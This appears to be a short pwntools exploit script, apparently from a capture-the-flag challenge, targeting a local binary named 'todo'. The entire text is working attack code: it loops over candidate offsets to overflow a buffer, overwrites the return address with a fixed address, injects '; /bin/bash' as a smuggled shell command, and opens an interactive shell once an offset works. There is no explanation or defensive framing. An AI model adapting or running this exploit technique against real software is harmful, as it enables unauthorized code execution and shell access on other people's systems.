from pwn import *

for offset in [64, 65, 66, 67, 68, 69, 70, 71, 72]:
    p = process('./todo', level='error')
    p.sendline(b'1')
    p.sendline(b'A' * offset + p64(0x401360))
    p.sendline(b'; /bin/bash')
    try:
        p.recvuntil(b'Enter directory name', timeout=1)
        print(f'[+] offset {offset} works!')
        p.interactive()
        break
    except:
        print(f'[-] offset {offset} failed')
        p.close()
